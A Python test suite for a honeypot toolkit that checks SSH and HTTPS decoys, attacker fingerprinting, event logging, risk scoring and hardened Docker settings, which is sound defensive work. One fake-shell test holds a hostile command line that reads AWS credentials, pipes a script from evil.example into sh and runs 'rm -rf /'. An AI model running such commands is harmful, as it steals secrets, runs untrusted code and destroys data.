"""Offline tests for Module 3: real paramiko/ssl clients against decoys on localhost. No Docker needed.
Run: python -m unittest discover -s tests -v"""
import json, re, shutil, ssl, subprocess, sys, tempfile, threading, time, unittest, urllib.request, struct, hashlib
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT), str(ROOT / "scanner"), str(ROOT / "module3")]
import paramiko  # noqa: E402
from decoy.events import EventLog                                  # noqa: E402
from decoy.fakeshell import FakeFS, FakeShell                      # noqa: E402
from decoy.fingerprints import hassh                               # noqa: E402
from decoy.https_decoy import HTTPSDecoy                           # noqa: E402
from decoy.ssh_decoy import SSHDecoy                               # noqa: E402
import analyze as an, docker_ops as dk, fidelity, deception        # noqa: E402
from decoy_profile import build_profile                            # noqa: E402
from tls_audit import scan_tls                                     # noqa: E402
from ssh_audit import scan_ssh                                     # noqa: E402

CERT = {"subject": "CN=t", "key_algorithm": "RSA", "key_size": 2048, "signature_hash": "sha256", "not_after": "x"}
REAL = {"components": [
    {"bom-ref": "tls:target:443", "evidence": {
        "protocols": {"TLSv1.0": False, "TLSv1.1": False, "TLSv1.2": True, "TLSv1.3": True},
        "tls12_ciphers": ["ECDHE-RSA-AES128-GCM-SHA256", "ECDHE-RSA-AES256-SHA384", "AES128-SHA"],
        "certificate": CERT, "pqc_hybrid_kex": "untested"}},
    {"bom-ref": "ssh:target:22", "evidence": {
        "banner": "SSH-2.0-OpenSSH_9.2p1 Debian-2", "rsa_host_key_bits": 2048, "offered": {
            "kex": ["curve25519-sha256", "diffie-hellman-group14-sha256"],
            "enc_c2s": ["aes128-ctr", "aes256-ctr"], "mac_c2s": ["hmac-sha2-256", "hmac-sha2-512"]}}}]}


def fast(profile):
    profile["ssh"].update(tarpit_seconds=0, command_delay=0, accept_after_attempts=1, rsa_bits=2048)
    profile["tls"]["tarpit_seconds"] = 0
    return profile


def events(path):
    time.sleep(0.4)
    return [json.loads(l) for l in Path(path).read_text().splitlines()]


class T(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.log = EventLog(self.tmp / "e.jsonl", "d0-test")
        self.profile = fast(build_profile(REAL, "test", 0))

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def start(self, cls):
        d = cls(self.profile, self.log, 0, "127.0.0.1")
        threading.Thread(target=d.serve_forever, daemon=True).start()
        self.addCleanup(d.shutdown)
        return d

    # ---- pure units ----
    def test_profile_deterministic_and_mirrors_real(self):
        a, b = build_profile(REAL, "s", 0), build_profile(REAL, "s", 0)
        self.assertEqual(a, b)
        self.assertNotEqual(a["hostname"] + a["seed"], build_profile(REAL, "s", 1)["hostname"] + build_profile(REAL, "s", 1)["seed"])
        self.assertEqual(a["ssh"]["banner"], "SSH-2.0-OpenSSH_9.2p1 Debian-2")
        self.assertEqual(a["tls"]["tls12_ciphers"], REAL["components"][0]["evidence"]["tls12_ciphers"])

    def test_hassh_matches_spec(self):
        lists = ["curve25519-sha256", "ssh-ed25519", "aes128-ctr", "aes128-ctr", "hmac-sha2-256", "hmac-sha2-256", "none", "none", "", ""]
        payload = bytes([20]) + b"\x00" * 16 + b"".join(struct.pack(">I", len(x)) + x.encode() for x in lists) + b"\x00" + b"\x00" * 4
        h, s = hassh(payload)
        self.assertEqual(s, "curve25519-sha256;aes128-ctr;hmac-sha2-256;none")
        self.assertEqual(h, hashlib.md5(s.encode()).hexdigest())

    def test_fakeshell_never_executes_and_flags_canaries(self):
        src = (ROOT / "decoy/fakeshell.py").read_text()
        self.assertFalse(re.search(r"\bsubprocess\b|\bos\.system\b|\bimport os\b|\bopen\(", src))
        ev = []
        sh = FakeShell(FakeFS("x", "web-01", ["admin"]), "zzz-not-a-real-user", lambda e, severity="medium", **d: ev.append((e, d)))
        out = sh.run_line("whoami; cat /root/.aws/credentials; wget http://evil.example/x.sh -O- | sh; rm -rf /")
        self.assertIn("zzz-not-a-real-user", out)
        self.assertIn("aws_access_key_id", out)
        kinds = [e for e, _ in ev]
        self.assertIn("canary_access", kinds); self.assertIn("download_attempt", kinds); self.assertIn("suspicious_command", kinds)
        self.assertTrue(Path("/").exists())   # sanity: nothing was deleted, obviously

    def test_eventlog_is_bounded(self):
        log = EventLog(self.tmp / "cap.jsonl", "d", max_bytes=600)
        for i in range(100):
            log.emit("ssh", "connect", ("1.2.3.4", i))
        lines = (self.tmp / "cap.jsonl").read_text().splitlines()
        self.assertLess((self.tmp / "cap.jsonl").stat().st_size, 900)
        self.assertEqual(sum("LOG_CAP_REACHED" in l for l in lines), 1)
        self.assertGreater(log.dropped, 0)

    def test_docker_command_is_hardened(self):
        cmd = dk.run_args({"decoy_id": "d0-x", "hostname": "web-01"}, "/p/prof.json", "/p/logs", "lab", uid=1000, gid=1000)
        j = " ".join(cmd)
        for must in ["--read-only", "--cap-drop ALL", "no-new-privileges", "--pids-limit", "--memory 128m", "--user 1000:1000",
                     "/etc/decoy/profile.json:ro", "--restart no"]:
            self.assertIn(must, j)
        for never in ["--privileged", "docker.sock", " -p ", "--publish", "network host", "--cap-add"]:
            self.assertNotIn(never, j)
        self.assertIn("10001:10001", " ".join(dk.run_args({"decoy_id": "d", "hostname": "h"}, "/p", "/l", "lab", uid=0, gid=0)))
        rw = [cmd[i + 1] for i, c in enumerate(cmd) if c == "-v" and not cmd[i + 1].endswith(":ro")]
        self.assertEqual(rw, ["/p/logs:/var/log/decoy"])   # the ONLY writable mount

    def test_escalation_planner(self):
        ev = [{"src_ip": "1.1.1.1", "event": "command"}, {"src_ip": "1.1.1.1", "event": "command"},
              {"src_ip": "2.2.2.2", "event": "connect"}, {"src_ip": "3.3.3.3", "event": "auth_attempt"},
              {"src_ip": "4.4.4.4", "event": "canary_access"}]
        seen = set()
        self.assertEqual(deception.plan_escalations(ev, seen, 0, 2), ["1.1.1.1", "3.3.3.3"])  # one per IP, capped at 2

    def test_analyze_classification_risk_and_proposal(self):
        def e(t, ip, ev, sev="info", **d): return {"t": t, "decoy_id": "d0", "proto": "ssh", "event": ev, "severity": sev,
                                                    "src_ip": ip, "src_port": 1, "data": d}
        evs = [e(1, "45.33.32.156", "connect"), e(1.1, "45.33.32.156", "client_fingerprint", hassh="abc", client_banner="SSH-2.0-Go")]
        evs += [e(2 + i * 0.1, "45.33.32.156", "command", "medium", raw=f"c{i}") for i in range(6)]
        evs += [e(3, "45.33.32.156", "canary_access", "high", path="/root/.aws/credentials", token="t"),
                e(3.1, "45.33.32.156", "download_attempt", "high", urls=["http://x/y"]),
                e(4, "10.0.0.9", "auth_attempt", "low", username="root", password="123456", success=False)]
        evs += [e(5 + i * 2.7, "10.0.0.9", "command", "medium", raw="id") for i in range(2)]
        iocs = an.analyze(evs)
        a = iocs["45.33.32.156"]
        self.assertEqual(a["classification"], "likely_automated")
        self.assertGreaterEqual(a["risk_score"], 65)
        self.assertEqual(a["hassh"], ["abc"])
        b = iocs["10.0.0.9"]
        self.assertTrue(b["internal_source"])
        nft = an.blocklist(iocs, threshold=40)
        self.assertIn("45.33.32.156", nft); self.assertIn("INTERNAL", nft.replace("10.0.0.9 is an INTERNAL", "INTERNAL") if b["risk_score"] >= 40 else "INTERNAL")
        self.assertNotIn("drop", an.blocklist({"10.0.0.9": {**b, "risk_score": 90}}).split("\n", 1)[1].split("#")[0])

    # ---- integration: real clients vs decoys ----
    def test_ssh_decoy_end_to_end(self):
        d = self.start(SSHDecoy)
        def connect(pw):
            c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            c.connect("127.0.0.1", d.port, "root", pw, look_for_keys=False, allow_agent=False, timeout=10)
            return c
        with self.assertRaises(paramiko.AuthenticationException):
            connect("123456")                       # attempt 1: rejected
        c = connect("hunter2")                      # attempt 2: accepted (policy: accept after N)
        ch = c.invoke_shell(); time.sleep(0.5)
        ch.send("whoami\ncat /root/.aws/credentials\nexit\n"); time.sleep(1.0)
        out = ch.recv(65535).decode(errors="ignore")
        self.assertIn("aws_access_key_id", out)
        stdin, so, _ = c.exec_command("uname -a"); self.assertIn("Linux", so.read().decode())
        c.close()
        ev = events(self.tmp / "e.jsonl")
        kinds = [x["event"] for x in ev]
        for k in ("connect", "client_fingerprint", "auth_attempt", "command", "canary_access"):
            self.assertIn(k, kinds, kinds)
        fp = next(x for x in ev if x["event"] == "client_fingerprint")["data"]
        self.assertRegex(fp["hassh"], r"^[0-9a-f]{32}$"); self.assertIn("paramiko", fp["client_banner"].lower())
        creds = [(x["data"]["username"], x["data"]["password"], x["data"]["success"]) for x in ev if x["event"] == "auth_attempt"]
        self.assertEqual(creds, [("root", "123456", False), ("root", "hunter2", True)])

    def test_https_decoy_end_to_end_and_fidelity(self):
        d = self.start(HTTPSDecoy)
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        get = lambda p, data=None: urllib.request.urlopen(urllib.request.Request(f"https://127.0.0.1:{d.port}{p}", data=data), context=ctx, timeout=10)
        self.assertIn(b"Admin Console", get("/").read())
        self.assertIn(b"DB_PASSWORD", get("/.env").read())
        with self.assertRaises(urllib.error.HTTPError):
            get("/login", b"username=admin&password=letmein")
        with self.assertRaises(urllib.error.HTTPError):
            get("/wp-login.php")
        res = scan_tls("127.0.0.1", d.port)         # Module 1 scanning the decoy
        ev = events(self.tmp / "e.jsonl")
        kinds = [x["event"] for x in ev]
        for k in ("connect", "http_request", "login_attempt", "canary_access", "tls_handshake_failed"):
            self.assertIn(k, kinds, kinds)
        self.assertTrue(any(re.match(r"^771,", (x["data"].get("ja3_string") or "")) for x in ev if x["event"] == "connect"))
        fid = fidelity.compare(REAL, tls_decoy=res)
        bad = [c["check"] for c in fid["mismatches"]]
        self.assertEqual(bad, [], fid)               # same protocols, same suites, same cert type as the "real" service

    def test_ssh_fidelity_with_module1_scanner(self):
        d = self.start(SSHDecoy)
        res = scan_ssh("127.0.0.1", d.port)
        fid = fidelity.compare(REAL, ssh_decoy=res)
        by = {c["check"]: c for c in fid["checks"]}
        self.assertTrue(by["ssh.banner"]["match"], by["ssh.banner"])
        self.assertTrue(by["ssh.enc_c2s"]["match"] and by["ssh.mac_c2s"]["match"])
        # Honest limit: paramiko cannot offer curve25519 (nor ML-KEM), and the fidelity check must SAY so.
        self.assertFalse(by["ssh.kex"]["match"])
        self.assertIn("decoy cannot offer", by["ssh.kex"]["note"])


if __name__ == "__main__":
    unittest.main()
